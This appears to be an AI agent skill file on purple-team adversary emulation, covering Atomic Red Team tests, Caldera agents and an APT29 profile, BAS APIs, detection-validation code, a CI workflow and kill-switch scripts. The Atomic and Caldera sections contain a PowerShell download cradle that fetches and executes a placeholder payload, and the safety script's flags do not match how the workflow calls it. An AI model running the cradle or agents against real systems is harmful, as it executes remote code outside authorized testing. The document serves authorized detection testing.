---
name: purple-team-adversary-emulation
description: Purple Team adversary emulation — Atomic Red Team, Caldera, BAS validation, MITRE ATT&CK coverage, detection validation, automated testing
category: security
risk: offensive
source: custom
source_type: original
date_added: "2026-12-31"
license: MIT
license_source: ""
compatibility:
  - antigravity
  - godot-prompter
metadata:
  author: "Blue Team SOC Track"
  version: "1.0.0"
  track: "blue-team-soc"
  prerequisites:
    - "Authorized scope (systems, network, time window)"
    - "Red Team / Purple Team authorization memo"
    - "Atomic Red Team / Caldera / BAS platform deployed"
    - "SIEM/EDR/NDR logging active for validation"
    - "Rollback/containment plan for production impact"
  related_skills:
    - "siem-engineering-sentinel-splunk-chronicle"
    - "detection-as-code-sigma-soar"
    - "edr-endpoint-telemetry-engineering"
    - "network-ids-nsm-zeek-suricata"
    - "enterprise-dfir-windows-cloud-linux"
    - "cti-stix-misp-opencti"
  tags:
    - "Purple Team"
    - "Adversary Emulation"
    - "Atomic Red Team"
    - "Caldera"
    - "BAS"
    - "Breach and Attack Simulation"
    - "MITRE ATT&CK"
    - "Detection Validation"
    - "Automated Testing"
---

## When to Use

Use this skill when you need to:
- Execute authorized adversary emulation (Atomic Red Team, Caldera, BAS)
- Validate detection coverage against MITRE ATT&CK techniques
- Test SIEM/EDR/NDR rules in controlled environment
- Measure detection latency, fidelity, and coverage gaps
- Automate purple team exercises (CI/CD integration)
- Generate detection validation reports for auditors
- Train SOC analysts with realistic attack scenarios
- Validate SOAR playbook effectiveness

**Do NOT use for:**
- Unauthorized penetration testing (requires explicit scope + authorization)
- Production impact without rollback plan
- Red Team operations without Purple Team collaboration
- Vulnerability scanning only (see `vulnerability-management-kev-epss-ssvc`)

---

## Prerequisites

### Access & Authorization
- **MUST HAVE** Written authorization (scope, systems, time window, rules of engagement)
- **MUST HAVE** Red Team / Purple Team lead approval
- **MUST HAVE** Production impact mitigation (maintenance window, canary systems)
- **MUST HAVE** Rollback/containment procedures documented
- **MUST NOT** execute without blue team monitoring active
- **MUST NOT** target systems outside authorized scope

### Technical Baseline
- **Atomic Red Team**: Atomic tests (YAML), Invoke-AtomicRedTeam (PowerShell), MITRE ATT&CK mapping
- **Caldera**: MITRE CALDERA™, Agents (Sandcat, Manx), Abilities, Adversary Profiles, Planners
- **BAS Platforms**: AttackIQ, SafeBreach, Cymulate, Picus, XM Cyber (commercial)
- **MITRE ATT&CK**: Enterprise Matrix, Techniques, Sub-techniques, Data Sources
- **Detection Validation**: True Positive Rate, False Positive Rate, Detection Latency, Coverage %
- **Safety**: Guardrails (scope limits, kill switches, blast radius), Reversibility

### Tooling
- **Atomic Red Team**: `Invoke-AtomicRedTeam`, `atomictest`, `RedTeam` PowerShell module
- **Caldera**: `caldera` server, `sandcat`/`manx` agents, `abilities`, `adversaries`, `operations`
- **BAS**: AttackIQ, SafeBreach, Cymulate, Picus, XM Cyber APIs
- **Validation**: `mitre-attack-navigator`, `attack-coverage`, custom dashboards
- **Safety**: `kill-switch` scripts, `scope-enforcement`, `rollback-automation`

---

## Core Content

### 1. Atomic Red Team Execution

```powershell
# Install Atomic Red Team
Install-Module -Name Invoke-AtomicRedTeam -Scope CurrentUser -Force

# List Available Atomic Tests
Get-AtomicTechnique -ShowAll

# Execute Single Atomic Test (T1059.001 - PowerShell)
Invoke-AtomicTest T1059.001 -TestNumbers 1 -GetPrereqs

# Execute All Tests for Technique
Invoke-AtomicTest T1059.001

# Execute with Custom Arguments
Invoke-AtomicTest T1053.005 -TestNumbers 1 -Arguments @{task_name="TestTask"; command="calc.exe"}

# Execute Multiple Techniques (Custom Adversary Profile)
$techniques = @("T1059.001", "T1053.005", "T1003.001", "T1021.004", "T1548.002")
foreach ($t in $techniques) {
    Invoke-AtomicTest $t -TestNumbers 1 -GetPrereqs
    Invoke-AtomicTest $t -TestNumbers 1
}

# Atomic Test Structure (YAML)
# attacks/T1059.001/T1059.001.yaml
attack_technique: T1059.001
display_name: PowerShell
atomic_tests:
  - name: PowerShell Download Cradle
    description: Execute PowerShell download cradle
    supported_platforms: [windows]
    input_arguments:
      url:
        description: URL to download
        type: string
        default: "https://example.com/payload.ps1"
    executor:
      name: powershell
      command: |
        IEX (New-Object Net.WebClient).DownloadString('#{url}')
    dependencies: []
```

### 2. Caldera Adversary Emulation

```bash
# Caldera Server (Docker)
docker run -d --name caldera \
  -p 8888:8888 \
  -v /opt/caldera:/opt/caldera \
  mitre/caldera:latest

# Caldera Agent (Sandcat - Windows)
# Download: https://github.com/mitre/caldera/releases/latest/download/sandcat.go
go build -o sandcat.exe sandcat.go
.\sandcat.exe -server http://CALDERA_IP:8888 -group red

# Caldera Agent (Manx - Linux)
go build -o manx manx.go
./manx -server http://CALDERA_IP:8888 -group red

# Caldera Web UI: http://CALDERA_IP:8888
# Default: admin / admin (change immediately!)
```

```yaml
# Caldera Ability (Atomic Test as Ability)
# abilities/atomic_t1059_001.yml
id: atomic-t1059-001-powershell-download
name: PowerShell Download Cradle (Atomic T1059.001)
description: Execute PowerShell download cradle
tactic: execution
technique_id: T1059.001
platforms:
  windows:
    psh:
      command: |
        IEX (New-Object Net.WebClient).DownloadString('https://example.com/payload.ps1')
      cleanup: |
        # No cleanup needed for this test
      parsers: []
      requirements: []
      privilege: ""
      timeout: 60
```

```yaml
# Caldera Adversary Profile (APT29-like)
# adversaries/apt29.yml
id: apt29-emulation
name: APT29 Emulation
description: Emulate APT29 (Cozy Bear) TTPs
atomic_ordering:
  - T1195.001  # Supply Chain (Simulated)
  - T1059.001  # PowerShell
  - T1053.005  # Scheduled Task
  - T1003.001  # LSASS Memory
  - T1556.002  # Password Filter
  - T1003.006  # DCSync
  - T1021.004  # Pass the Hash
  - T1070.004  # File Deletion
  - T1071.001  # Web Protocols
  - T1041      # Exfiltration Over C2 Channel
```

```bash
# Run Caldera Operation
# Via API
curl -X POST http://CALDERA_IP:8888/api/v2/operations \
  -H "KEY: ADMIN_API_KEY" \
  -H "Content-Type: application/json" \
  -d '{
    "name": "APT29 Emulation Run",
    "adversary_id": "apt29-emulation",
    "group": "red",
    "planner": "batch",
    "source": "manual",
    "state": "running"
  }'

# Monitor Operation
curl -X GET http://CALDERA_IP:8888/api/v2/operations/OPERATION_ID \
  -H "KEY: ADMIN_API_KEY"
```

### 3. BAS (Breach and Attack Simulation) Platforms

```text
BAS Platform Comparison:

| Platform | Deployment | Techniques | Safety | Integration | Cost |
|----------|------------|------------|--------|-------------|------|
| AttackIQ | Agent/Cloud | 500+ | Guardrails, Rollback | SIEM, EDR, SOAR, Ticketing | $$$$ |
| SafeBreach | Agent/Cloud | 300+ | Blast Radius, Kill Switch | SIEM, EDR, SOAR, GRC | $$$$ |
| Cymulate | Agent/Cloud | 200+ | Safe Mode, Rollback | SIEM, EDR, Email, Web | $$$ |
| Picus | Agent/Cloud | 400+ | Safe Execution, Revert | SIEM, EDR, SOAR, CMDB | $$$ |
| XM Cyber | Agentless/Cloud | 200+ | Attack Path, Safe | SIEM, EDR, Cloud, CMDB | $$$$ |

BAS Workflow:
1. **Scope Definition**: Systems, Network Segments, Time Window
2. **Scenario Selection**: MITRE ATT&CK Techniques, Adversary Profiles
2. **Safety Configuration**: Blast Radius, Kill Switch, Rollback Points
3. **Execution**: Scheduled or On-Demand
4. **Validation**: Detection Coverage, Latency, Fidelity
5. **Reporting**: Gap Analysis, Risk Score, Remediation Priorities
6. **Remediation Tracking**: Ticket Integration, Retest
```

```python
# BAS API Example (Generic)
import requests

class BASClient:
    def __init__(self, base_url, api_key):
        self.base_url = base_url
        self.headers = {"Authorization": f"Bearer {api_key}", "Content-Type": "application/json"}
    
    def create_assessment(self, name, scope, techniques, safety):
        payload = {
            "name": name,
            "scope": scope,  # {"agents": ["agent-1", "agent-2"], "network": "10.0.0.0/16"}
            "techniques": techniques,  # ["T1059.001", "T1053.005", ...]
            "adversary_profile": "APT29",
            "safety": safety  # {"blast_radius": "single_host", "kill_switch": true, "rollback": true}
        }
        return requests.post(f"{self.base_url}/assessments", json=payload, headers=self.headers)
    
    def start_assessment(self, assessment_id):
        return requests.post(f"{self.base_url}/assessments/{assessment_id}/start", headers=self.headers)
    
    def get_results(self, assessment_id):
        return requests.get(f"{self.base_url}/assessments/{assessment_id}/results", headers=self.headers)
    
    def get_coverage_report(self, assessment_id):
        return requests.get(f"{self.base_url}/assessments/{assessment_id}/coverage", headers=self.headers)

# Usage
bas = BASClient("https://bas.example.com", "API_KEY")
assessment = bas.create_assessment(
    name="Monthly Purple Team",
    scope={"agents": ["prod-web-01", "prod-db-01"], "network": "10.1.0.0/16"},
    techniques=["T1059.001", "T1053.005", "T1003.001", "T1021.004", "T1548.002"],
    safety={"blast_radius": "single_host", "kill_switch": true, "auto_rollback": true}
)
bas.start_assessment(assessment.json()["id"])
# Wait for completion...
results = bas.get_results(assessment.json()["id"])
coverage = bas.get_coverage_report(assessment.json()["id"])
```

### 4. Detection Validation & Coverage Measurement

```python
# Detection Validation Framework
class DetectionValidator:
    def __init__(self, siem_client, edr_client, ndr_client):
        self.siem = siem_client
        self.edr = edr_client
        self.ndr = ndr_client
    
    def validate_technique(self, technique_id, test_results):
        """
        Validate detection for a MITRE ATT&CK technique
        Returns: DetectionResult (detected, latency, fidelity, gaps)
        """
        # Query each detection layer
        siem_alerts = self.siem.query_alerts(technique_id, test_results.time_window)
        edr_alerts = self.edr.query_alerts(technique_id, test_results.time_window)
        ndr_alerts = self.ndr.query_alerts(technique_id, test_results.time_window)
        
        # Correlate
        all_alerts = siem_alerts + edr_alerts + ndr_alerts
        detected = len(all_alerts) > 0
        
        # Latency (time from test execution to alert)
        latencies = [alert.timestamp - test_results.execution_time for alert in all_alerts]
        avg_latency = sum(latencies) / len(latencies) if latencies else None
        
        # Fidelity (True Positive vs False Positive)
        # Requires ground truth from test execution
        tp = sum(1 for a in all_alerts if a.correlates_with_test(test_results))
        fp = len(all_alerts) - tp
        fidelity = tp / len(all_alerts) if all_alerts else 0
        
        return {
            "technique": technique_id,
            "detected": detected,
            "detection_layers": {
                "siem": len(siem_alerts) > 0,
                "edr": len(edr_alerts) > 0,
                "ndr": len(ndr_alerts) > 0
            },
            "latency_seconds": avg_latency,
            "fidelity": fidelity,
            "alert_count": len(all_alerts),
            "gaps": self.identify_gaps(technique_id, all_alerts)
        }
    
    def identify_gaps(self, technique_id, alerts):
        """Identify detection gaps for a technique"""
        # Check data source coverage
        # Check rule existence
        # Check rule tuning
        gaps = []
        if not any(a.source == "edr" for a in alerts):
            gaps.append("No EDR detection - check telemetry collection")
        if not any(a.source == "ndr" for a in alerts):
            gaps.append("No Network detection - check Zeek/Suricata coverage")
        if not any(a.source == "siem" for a in alerts):
            gaps.append("No SIEM correlation - check rule deployment")
        return gaps

# MITRE ATT&CK Coverage Dashboard
def generate_coverage_report(validation_results):
    total_techniques = len(validation_results)
    detected = sum(1 for r in validation_results if r["detected"])
    coverage_pct = (detected / total_techniques) * 100
    
    # By Tactic
    tactic_coverage = {}
    for r in validation_results:
        tactic = get_tactic_for_technique(r["technique"])
        if tactic not in tactic_coverage:
            tactic_coverage[tactic] = {"total": 0, "detected": 0}
        tactic_coverage[tactic]["total"] += 1
        if r["detected"]:
            tactic_coverage[tactic]["detected"] += 1
    
    return {
        "overall_coverage": coverage_pct,
        "total_techniques": total_techniques,
        "detected": detected,
        "tactic_coverage": {
            t: (v["detected"] / v["total"]) * 100 
            for t, v in tactic_coverage.items()
        },
        "gaps": [r for r in validation_results if not r["detected"]],
        "latency_p50": percentile([r["latency_seconds"] for r in validation_results if r["latency_seconds"]], 50),
        "latency_p95": percentile([r["latency_seconds"] for r in validation_results if r["latency_seconds"]], 95)
    }
```

### 5. Purple Team Exercise Framework

```text
Purple Team Exercise Structure:

Phase 1: Planning (2 weeks before)
- Scope: Systems, Network, Time Window (e.g., 4-hour window)
- Authorization: Signed memo, Rules of Engagement
- Objectives: Validate top 20 MITRE techniques, Test new rules
- Safety: Blast radius (single subnet), Kill switch, Rollback plan
- Teams: Red (emulation), Blue (detection), Purple (coordination)
- Communication: Dedicated Slack/Teams, Bridge call

Phase 2: Execution (Exercise Day)
- 09:00 - Kickoff, Safety Brief
- 09:30 - Baseline: Verify logging, SIEM/EDR/NDR health
- 10:00 - Wave 1: Initial Access (T1190, T1566, T1078)
- 11:00 - Wave 2: Execution/Persistence (T1059, T1053, T1547)
- 12:00 - Lunch / Blue Team Triage
- 13:00 - Wave 3: Privilege Escalation/Lateral (T1003, T1021, T1548)
- 14:00 - Wave 4: Collection/Exfil (T1005, T1041, T1567)
- 15:00 - Cleanup: Kill switch, Verify rollback
- 15:30 - Hot Wash: Immediate findings, Quick wins

Phase 3: Analysis (1 week)
- Detection Validation: Per technique results
- Gap Analysis: MITRE Coverage Heatmap
- Rule Tuning: FP reduction, New rules needed
- SOAR Validation: Playbook triggers, Containment time
- Reporting: Executive Summary, Technical Details, Remediation Plan

Phase 4: Remediation (Ongoing)
- Rule Development: New Sigma rules for gaps
- Rule Tuning: FP reduction for noisy rules
- Telemetry Gaps: Deploy additional sensors
- SOAR Updates: New playbooks, Improved containment
- Retest: Schedule follow-up exercise
```

### 6. Automated Purple Team CI/CD

```yaml
# .github/workflows/purple-team.yml
name: Automated Purple Team Validation

on:
  schedule:
    - cron: '0 2 * * 1'  # Weekly Monday 2 AM
  workflow_dispatch:
    inputs:
      techniques:
        description: 'Comma-separated techniques'
        required: false
        default: 'T1059.001,T1053.005,T1003.001'

jobs:
  purple-team:
    runs-on: [self-hosted, purple-team]  # Dedicated runner with Atomic/Caldera
    timeout-minutes: 120
    steps:
      - uses: actions/checkout@v4
      
      - name: Setup Environment
        run: |
          # Verify safety controls
          ./scripts/safety_check.sh --scope ${{ github.event.inputs.scope }}
          # Verify blue team monitoring
          ./scripts/verify_monitoring.sh
      
      - name: Execute Atomic Tests
        run: |
          TECHNIQUES="${{ github.event.inputs.techniques }}"
          for t in $(echo $TECHNIQUES | tr ',' ' '); do
            echo "Executing $t..."
            pwsh -Command "Invoke-AtomicTest $t -TestNumbers 1"
            sleep 30  # Allow detection time
          done
      
      - name: Wait for Detection Processing
        run: sleep 300  # 5 minutes for SIEM/EDR processing
      
      - name: Validate Detections
        run: |
          python scripts/validate_detections.py \
            --techniques "${{ github.event.inputs.techniques }}" \
            --time-window 30m \
            --output validation-results.json
      
      - name: Generate Coverage Report
        run: |
          python scripts/generate_coverage.py validation-results.json > coverage-report.md
      
      - name: Upload Results
        uses: actions/upload-artifact@v4
        with:
          name: purple-team-results
          path: |
            validation-results.json
            coverage-report.md
      
      - name: Notify on Gaps
        if: failure()
        run: |
          python scripts/notify_gaps.py validation-results.json
      
      - name: Cleanup & Safety Verification
        if: always()
        run: |
          ./scripts/verify_rollback.sh
          ./scripts/safety_check.sh --post-exercise
```

### 7. Safety & Guardrails

```bash
# Safety Check Script (Pre/Post Exercise)
#!/bin/bash
# scripts/safety_check.sh

SCOPE_FILE="/etc/purple-team/scope.txt"
KILL_SWITCH="/tmp/purple-team-kill-switch"

pre_check() {
    echo "=== PRE-EXERCISE SAFETY CHECK ==="
    
    # 1. Verify Authorization
    if [ ! -f "/etc/purple-team/authorization.pdf" ]; then
        echo "ERROR: No authorization document"
        exit 1
    fi
    
    # 2. Verify Scope
    if [ ! -f "$SCOPE_FILE" ]; then
        echo "ERROR: No scope file"
        exit 1
    fi
    echo "Scope: $(cat $SCOPE_FILE)"
    
    # 3. Verify Blue Team Monitoring
    if ! ./scripts/verify_monitoring.sh; then
        echo "ERROR: Blue team monitoring not healthy"
        exit 1
    fi
    
    # 4. Create Kill Switch
    touch $KILL_SWITCH
    echo "Kill switch created: $KILL_SWITCH"
    
    # 5. Verify Rollback Capability
    if ! ./scripts/verify_rollback.sh --dry-run; then
        echo "ERROR: Rollback not verified"
        exit 1
    fi
    
    echo "=== PRE-CHECK PASSED ==="
}

post_check() {
    echo "=== POST-EXERCISE SAFETY CHECK ==="
    
    # 1. Verify Kill Switch Activated
    if [ -f $KILL_SWITCH ]; then
        echo "Activating kill switch..."
        ./scripts/activate_kill_switch.sh
    fi
    
    # 2. Verify All Agents Stopped
    ./scripts/verify_agents_stopped.sh
    
    # 3. Verify Rollback Complete
    ./scripts/verify_rollback.sh --verify
    
    # 4. Verify No Persistent Changes
    ./scripts/verify_no_persistent_changes.sh
    
    # 5. Remove Kill Switch
    rm -f $KILL_SWITCH
    
    echo "=== POST-CHECK COMPLETE ==="
}

case "$1" in
    --pre) pre_check ;;
    --post) post_check ;;
    *) echo "Usage: $0 --pre|--post"; exit 1 ;;
esac
```

```bash
# Kill Switch Activation
#!/bin/bash
# scripts/activate_kill_switch.sh

echo "ACTIVATING KILL SWITCH - STOPPING ALL EMULATION"

# 1. Stop Atomic Red Team Processes
pkill -f "Invoke-AtomicTest"
pkill -f "AtomicRedTeam"

# 2. Stop Caldera Agents
pkill -f "sandcat"
pkill -f "manx"
# Via Caldera API
curl -X POST http://CALDERA:8888/api/v2/operations/stop-all -H "KEY: $ADMIN_KEY"

# 3. Stop BAS Agents
# Via BAS API
curl -X POST https://bas.example.com/api/assessments/stop-all -H "Authorization: Bearer $BAS_KEY"

# 4. Network Isolation (if needed)
# iptables -A INPUT -j DROP
# iptables -A OUTPUT -j DROP

# 5. Notify Blue Team
curl -X POST https://hooks.slack.com/services/... -d '{"text": "🛑 PURPLE TEAM KILL SWITCH ACTIVATED"}'

echo "KILL SWITCH ACTIVATED - ALL EMULATION STOPPED"
```